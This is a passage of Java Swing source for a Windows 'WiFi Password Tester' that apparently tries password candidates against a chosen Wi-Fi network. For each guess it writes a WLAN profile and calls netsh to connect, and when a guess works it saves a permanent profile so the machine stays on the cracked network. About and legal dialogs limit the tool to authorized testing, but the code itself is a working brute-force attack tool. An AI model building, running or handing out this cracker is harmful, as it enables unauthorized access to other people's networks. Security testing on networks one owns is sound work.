        int pollIntervalMs = Math.min(100, Math.max(20, maxPollMs / 3));
        log("Config: max " + timeoutSec + "s per try, polling every " + pollIntervalMs + "ms");

        CandidateIterator it = candidates.iterator();
        try {
            while (it.hasNext()) {
                if (stopRequested) return false;
                while (paused && !stopRequested) Thread.sleep(150);
                if (stopRequested) return false;

                String password = it.next();
                if (password == null) continue;
                password = password.trim();
                if (password.isEmpty()) continue;

                final String pw = password;
                SwingUtilities.invokeLater(() -> currentPasswordLabel.setText("Trying:  " + pw));
                long tryStart = System.currentTimeMillis();
                log("Trying password: " + password);

                String profileXml = createProfileXml(tempProfileName, network.ssid, network.auth, network.encryption, password);
                Files.write(tempProfile, profileXml.getBytes(StandardCharsets.UTF_8));
                runQuietCommand("netsh", "wlan", "add", "profile", "filename=" + tempProfile.toString(), "user=current");
                runQuietCommand("netsh", "wlan", "connect", "name=" + tempProfileName);

                boolean connected = false;
                int waited = 0;
                int initialDelay = Math.min(50, Math.max(15, maxPollMs / 2));
                Thread.sleep(initialDelay);
                waited += initialDelay;
                while (waited < maxPollMs) {
                    if (stopRequested) break;
                    String[] stateInfo = getWiFiState();
                    String state = stateInfo[0];
                    String connectedSSID = stateInfo[1];
                    if ("connected".equalsIgnoreCase(state)) {
                        if (connectedSSID == null || connectedSSID.trim().isEmpty() || connectedSSID.trim().equalsIgnoreCase(network.ssid.trim())) {
                            connected = true; break;
                        }
                    }
                    if (waited >= (maxPollMs / 2) && ("disconnected".equalsIgnoreCase(state) || state == null || state.isEmpty())) break;
                    Thread.sleep(pollIntervalMs);
                    waited += pollIntervalMs;
                }

                long tryDuration = System.currentTimeMillis() - tryStart;
                testedPasswords++;
                if (connected) {
                    foundPassword = password;
                    log("[OK] Password matched in " + tryDuration + "ms!");
                    // Persist a permanent profile named after the SSID so Windows stays
                    // connected and auto-reconnects after the temp profile is cleaned up.
                    saveConnection(network, password);
                    return true;
                } else {
                    log("[--] Failed (took " + tryDuration + "ms)");
                }
                runQuietCommand("netsh", "wlan", "delete", "profile", "name=" + tempProfileName);
            }
        } finally {
            it.close();
            Files.deleteIfExists(tempProfile);
            runQuietCommand("netsh", "wlan", "delete", "profile", "name=" + tempProfileName);
        }
        return false;
    }

    /**
     * Saves a permanent Wi-Fi profile named after the SSID and connects to it, so the
     * system stays connected after the throwaway "WiFiTester_Temp" profile is deleted.
     * Without this, deleting the temp profile (used during cracking) drops the connection.
     */
    private static boolean isAscii(String s) {
        if (s == null) return true;
        for (int i = 0; i < s.length(); i++) if (s.charAt(i) > 127) return false;
        return true;
    }

    /** Deletes any saved profile whose name is exactly this SSID or a Windows " N" duplicate of it. */
    private void deleteSsidProfiles(String ssid) {
        if (ssid == null || ssid.isEmpty()) return;
        try {
            Pattern dup = Pattern.compile("^" + Pattern.quote(ssid) + " \\d+$");
            for (String p : getSavedProfiles()) {
                if (p.equals(ssid) || dup.matcher(p).matches()) {
                    runNetshUnicode("netsh wlan delete profile name=\"" + p + "\"");
                }
            }
        } catch (Exception ignored) {}
    }

    /**
     * Persists the cracked network so Windows stays connected and auto-reconnects.
     *
     * Java passes process arguments in the platform charset (Cp1252 here), so a Unicode SSID
     * like "CosmicHacker✘∞" cannot be passed to `netsh wlan connect name=<ssid>` without being
     * mangled. We therefore:
     *   1. Write the profile as a UTF-8 file (SSID is correct there via hex + escaped name).
     *   2. Give the PROFILE an ASCII-safe name when the SSID isn't ASCII, and connect by that
     *      ASCII name — so no Unicode ever crosses the argument boundary.
     *   3. Verify the connection is actually up before returning (the temp profile is deleted
     *      right after, so we must already be connected through this profile).
     * A fixed fallback name is reused, so repeated cracks don't pile up duplicate profiles.
     */
    private void saveConnection(WiFiNetwork network, String password) {
        Path permProfile = null;
        try {
            // Save the profile under the REAL SSID so Windows shows the proper network name.
            // The SSID is written correctly via the UTF-8 profile file; the connect command is
            // issued Unicode-safely (PowerShell EncodedCommand) so non-ASCII names still work.
            String profileName = network.ssid;
            // Remove any existing profiles for this exact SSID (and Windows' " 2"/" 3" variants)
            // first, so we never accumulate duplicates for the same network.
            deleteSsidProfiles(profileName);
            String xml = createProfileXml(profileName, network.ssid, network.auth, network.encryption, password);
            permProfile = Files.createTempFile("wifi-perm-", ".xml");
            Files.write(permProfile, xml.getBytes(StandardCharsets.UTF_8));
            runQuietCommand("netsh", "wlan", "add", "profile", "filename=" + permProfile.toString(), "user=current");
            if (isAscii(profileName)) runQuietCommand("netsh", "wlan", "connect", "name=" + profileName);
            else runNetshUnicode("netsh wlan connect name=\"" + profileName + "\"");

            // Verify we're actually connected through this profile before the temp profile is removed.
            boolean up = false;
            for (int i = 0; i < 16 && !stopRequested; i++) {
                String[] st = getWiFiState();
                if ("connected".equalsIgnoreCase(st[0])) { up = true; break; }
                Thread.sleep(500);
            }
            // Remove the old ASCII fallback profile from earlier builds — but ONLY once we've
            // confirmed the real-SSID profile is the active one, so a failed connect can't drop us.
            if (up && profileName.equals(val(getInterfaceInfo(), "Profile"))) {
                runQuietCommand("netsh", "wlan", "delete", "profile", "name=WiFiTester_Saved");
            }

            if (up) log("Saved profile \"" + profileName + "\" and connected — Windows will auto-reconnect.");
            else log("Saved profile \"" + profileName + "\"; waiting on Windows to associate (auto-reconnect is on).");
        } catch (Exception ex) {
            log("Warning: could not persist connection: " + ex.getMessage());
        } finally {
            if (permProfile != null) {
                try { Files.deleteIfExists(permProfile); } catch (IOException ignored) {}
            }
        }
    }

    /**
     * Runs a netsh command whose arguments may contain non-ASCII (e.g. a Unicode SSID profile
     * name). Java passes process args in Cp1252, which mangles such characters, so we hand the
     * whole command to PowerShell as a Base64 UTF-16LE -EncodedCommand (the base64 itself is
     * ASCII) — PowerShell then invokes netsh with the characters intact.
     */
    private void runNetshUnicode(String command) {
        try {
            String b64 = java.util.Base64.getEncoder().encodeToString(command.getBytes(StandardCharsets.UTF_16LE));
            runQuietCommand("powershell", "-NoProfile", "-NonInteractive", "-EncodedCommand", b64);
        } catch (Exception ex) {
            log("Command error: " + ex.getMessage());
        }
    }

    private void runQuietCommand(String... cmd) throws IOException, InterruptedException {
        ProcessBuilder pb = new ProcessBuilder(cmd);
        File nul = new File("NUL");
        pb.redirectOutput(ProcessBuilder.Redirect.to(nul));
        pb.redirectError(ProcessBuilder.Redirect.to(nul));
        Process p = pb.start();
        p.waitFor();
    }

    private String[] getWiFiState() throws IOException, InterruptedException {
        ProcessBuilder pb = new ProcessBuilder("cmd.exe", "/c", "chcp 65001 >nul && netsh wlan show interfaces");
        pb.redirectErrorStream(true);
        Process process = pb.start();
        BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream(), StandardCharsets.UTF_8));
        String line;
        Pattern ssidPattern = Pattern.compile("^\\s*SSID\\s+: (.+)$");
        Pattern statePattern = Pattern.compile("^\\s*State\\s+: (.+)$");
        String currentSSID = null, state = null;
        while ((line = reader.readLine()) != null) {
            line = line.trim();
            Matcher m = ssidPattern.matcher(line);
            if (m.find()) { currentSSID = m.group(1).trim(); continue; }
            m = statePattern.matcher(line);
            if (m.find()) state = m.group(1).trim();
        }
        process.waitFor();
        return new String[]{state, currentSSID};
    }

    private String createProfileXml(String profileName, String ssid, String auth, String encryption, String password) {
        String authXml, encryptXml;
        if (auth == null) auth = "";
        if (encryption == null) encryption = "";
        if (auth.toLowerCase().contains("wpa3")) authXml = "WPA3SAE";
        else if (auth.toLowerCase().contains("wpa2")) authXml = "WPA2PSK";
        else if (auth.toLowerCase().contains("wpa")) authXml = "WPAPSK";
        else if (auth.toLowerCase().contains("open")) authXml = "open";
        else authXml = "WPA2PSK";
        if (encryption.toLowerCase().contains("aes") || encryption.toLowerCase().contains("ccmp") || encryption.toLowerCase().contains("gcmp")) encryptXml = "AES";
        else if (encryption.toLowerCase().contains("tkip")) encryptXml = "TKIP";
        else encryptXml = "AES";
        String hexSsid = toHex(ssid);
        String safePassword = escapeXml(password);
        String safeName = escapeXml(profileName);
        String safeSsid = escapeXml(ssid);
        if (authXml.equalsIgnoreCase("open")) {
            return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n" +
                    "<WLANProfile xmlns=\"http://www.microsoft.com/networking/WLAN/profile/v1\">\n" +
                    "    <name>" + safeName + "</name>\n" +
                    "    <SSIDConfig>\n        <SSID>\n            <hex>" + hexSsid + "</hex>\n            <name>" + safeSsid + "</name>\n        </SSID>\n    </SSIDConfig>\n" +
                    "    <connectionType>ESS</connectionType>\n    <connectionMode>auto</connectionMode>\n" +
                    "    <MSM>\n        <security>\n            <authEncryption>\n                <authentication>open</authentication>\n                <encryption>none</encryption>\n                <useOneX>false</useOneX>\n            </authEncryption>\n        </security>\n    </MSM>\n" +
                    "</WLANProfile>";
        }
        return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n" +
                "<WLANProfile xmlns=\"http://www.microsoft.com/networking/WLAN/profile/v1\">\n" +
                "    <name>" + safeName + "</name>\n" +
                "    <SSIDConfig>\n        <SSID>\n            <hex>" + hexSsid + "</hex>\n            <name>" + safeSsid + "</name>\n        </SSID>\n    </SSIDConfig>\n" +
                "    <connectionType>ESS</connectionType>\n    <connectionMode>auto</connectionMode>\n" +
                "    <MSM>\n        <security>\n            <authEncryption>\n                <authentication>" + authXml + "</authentication>\n                <encryption>" + encryptXml + "</encryption>\n                <useOneX>false</useOneX>\n            </authEncryption>\n" +
                "            <sharedKey>\n                <keyType>passPhrase</keyType>\n                <protected>false</protected>\n                <keyMaterial>" + safePassword + "</keyMaterial>\n            </sharedKey>\n        </security>\n    </MSM>\n" +
                "</WLANProfile>";
    }

    // ==================== Help dialogs ====================

    private void showAbout() {
        JOptionPane.showMessageDialog(this,
                "WiFi Password Tester v4\n\n"
                + "A Java Swing tool for ethical, authorized Wi-Fi security testing.\n"
                + "Modes: Dictionary, Dictionary + Rules, Brute Force, Mask/Pattern.\n\n"
                + "For educational and authorized penetration testing only.",
                "About", JOptionPane.INFORMATION_MESSAGE);
    }

    private void showShortcuts() {
        String m = (Toolkit.getDefaultToolkit().getMenuShortcutKeyMask() == InputEvent.META_MASK) ? "Cmd" : "Ctrl";
        JOptionPane.showMessageDialog(this,
                m + "+O\tOpen wordlist\n"
                + m + "+S\tSave log\n"
                + m + "+R\tRescan networks\n"
                + m + "+L\tClear log",
                "Keyboard Shortcuts", JOptionPane.INFORMATION_MESSAGE);
    }

    private void showLegal() {
        JOptionPane.showMessageDialog(this,
                "Legal & Ethics\n\n"
                + "This tool must only be used on networks you own or are explicitly\n"
                + "authorized to test. Unauthorized access to computer networks is\n"
                + "illegal in most jurisdictions and may carry serious penalties.\n\n"
                + "You are solely responsible for how you use this software.",
                "Legal & Ethics", JOptionPane.WARNING_MESSAGE);
    }

    // ==================== Model ====================



    /** Applies the current palette to shared UIManager keys (menus, tooltips, tabs, dialogs). */
    private void applyUiManagerColors() {
        UIManager.put("ToolTip.background", BG_INPUT);
        UIManager.put("ToolTip.foreground", TEXT_PRIMARY);
        UIManager.put("ToolTip.border", BorderFactory.createLineBorder(BORDER_COLOR));
        UIManager.put("OptionPane.background", BG_PANEL);
        UIManager.put("OptionPane.messageForeground", TEXT_PRIMARY);
        UIManager.put("Panel.background", BG_PANEL);
        UIManager.put("Button.background", BG_INPUT);
        UIManager.put("Button.foreground", TEXT_PRIMARY);
        UIManager.put("MenuBar.background", BG_PANEL);
        UIManager.put("Menu.foreground", TEXT_SECONDARY);
        UIManager.put("MenuItem.background", BG_PANEL);
        UIManager.put("MenuItem.foreground", TEXT_PRIMARY);
        UIManager.put("PopupMenu.background", BG_PANEL);
        UIManager.put("RadioButtonMenuItem.background", BG_PANEL);
        UIManager.put("RadioButtonMenuItem.foreground", TEXT_PRIMARY);
        UIManager.put("CheckBoxMenuItem.background", BG_PANEL);
        UIManager.put("CheckBoxMenuItem.foreground", TEXT_PRIMARY);
        UIManager.put("ComboBox.background", BG_INPUT);
        UIManager.put("ComboBox.foreground", TEXT_PRIMARY);
        UIManager.put("ComboBox.selectionBackground", ACCENT);
        UIManager.put("TabbedPane.background", BG_PANEL);
        UIManager.put("TabbedPane.foreground", TEXT_PRIMARY);
        UIManager.put("TabbedPane.selected", BG_CARD);
        UIManager.put("TabbedPane.contentAreaColor", BG_DARK);
        UIManager.put("TabbedPane.light", BORDER_COLOR);
        UIManager.put("TabbedPane.darkShadow", BG_DARK);
        UIManager.put("TabbedPane.shadow", BG_DARK);
        UIManager.put("TabbedPane.focus", ACCENT);
        UIManager.put("TabbedPane.borderHightlightColor", BORDER_COLOR);
        UIManager.put("TabbedPane.selectHighlight", BORDER_COLOR);
        UIManager.put("TabbedPane.unselectedBackground", BG_PANEL);
        UIManager.put("TabbedPane.contentBorderInsets", new Insets(0, 0, 0, 0));
        UIManager.put("TabbedPane.tabInsets", new Insets(11, 22, 11, 22));
        UIManager.put("TabbedPane.selectedTabPadInsets", new Insets(2, 2, 2, 2));
        UIManager.put("TabbedPane.tabAreaInsets", new Insets(4, 6, 0, 6));
        UIManager.put("TabbedPane.textIconGap", 8);
    }
}

